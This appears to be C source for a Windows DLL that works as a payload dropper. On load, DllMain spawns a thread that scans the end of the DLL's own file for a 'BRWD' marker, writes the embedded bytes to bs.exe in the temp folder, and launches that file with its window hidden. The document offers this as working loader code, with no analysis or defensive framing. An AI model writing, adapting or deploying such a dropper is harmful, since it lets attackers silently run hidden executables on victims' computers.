#include <windows.h>
#include <stdio.h>

#define CONFIG_MAGIC    "BRWD"
#define CONFIG_MAGIC_LEN 4
#define MODE_EMBEDDED   0x02

static char gModulePath[MAX_PATH];
static char gConfigBuf[2048];
static int  gConfigLen;

static int FindConfig(void) {
    HANDLE hFile;
    DWORD bytesRead, readPos, i;
    LARGE_INTEGER liSize;

    hFile = CreateFileA(gModulePath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        return -1;

    if (!GetFileSizeEx(hFile, &liSize)) {
        CloseHandle(hFile);
        return -1;
    }

    readPos = (DWORD)liSize.QuadPart - 4096;
    if (readPos > (DWORD)liSize.QuadPart) readPos = 0;
    SetFilePointer(hFile, readPos, NULL, FILE_BEGIN);

    gConfigLen = 0;
    ReadFile(hFile, gConfigBuf, sizeof(gConfigBuf) - 1, &bytesRead, NULL);
    gConfigBuf[bytesRead] = '\0';
    CloseHandle(hFile);

    for (i = bytesRead - CONFIG_MAGIC_LEN; i > 0; i--) {
        if (gConfigBuf[i]   == 'B' && gConfigBuf[i+1] == 'R' &&
            gConfigBuf[i+2] == 'W' && gConfigBuf[i+3] == 'D') {
            return (int)i;
        }
    }
    return -1;
}

static DWORD WINAPI RunnerThread(LPVOID param) {
    (void)param;
    int cfgOff;
    unsigned char mode;
    unsigned int embLen;
    char tmpPath[MAX_PATH];
    char cmdLine[1200];
    HANDLE hFile;
    DWORD written;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    cfgOff = FindConfig();
    if (cfgOff < 0) return 1;

    mode = (unsigned char)gConfigBuf[cfgOff + CONFIG_MAGIC_LEN];

    if (mode == MODE_EMBEDDED) {
        embLen = *(unsigned int *)(gConfigBuf + cfgOff + CONFIG_MAGIC_LEN + 1);
        if (embLen > 2*1024*1024) return 1;

        GetTempPathA(MAX_PATH, tmpPath);
        strcat(tmpPath, "bs.exe");

        hFile = CreateFileA(tmpPath, GENERIC_WRITE, 0, NULL,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile == INVALID_HANDLE_VALUE) return 1;
        WriteFile(hFile, gConfigBuf + cfgOff + CONFIG_MAGIC_LEN + 5, embLen, &written, NULL);
        CloseHandle(hFile);

        snprintf(cmdLine, sizeof(cmdLine), "\"%s\"", tmpPath);
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        return 1;
    }

    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    (void)lpReserved;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        GetModuleFileNameA(hModule, gModulePath, MAX_PATH);
        HANDLE hThread = CreateThread(NULL, 0, RunnerThread, NULL, 0, NULL);
        if (hThread) CloseHandle(hThread);
    }
    return TRUE;
}
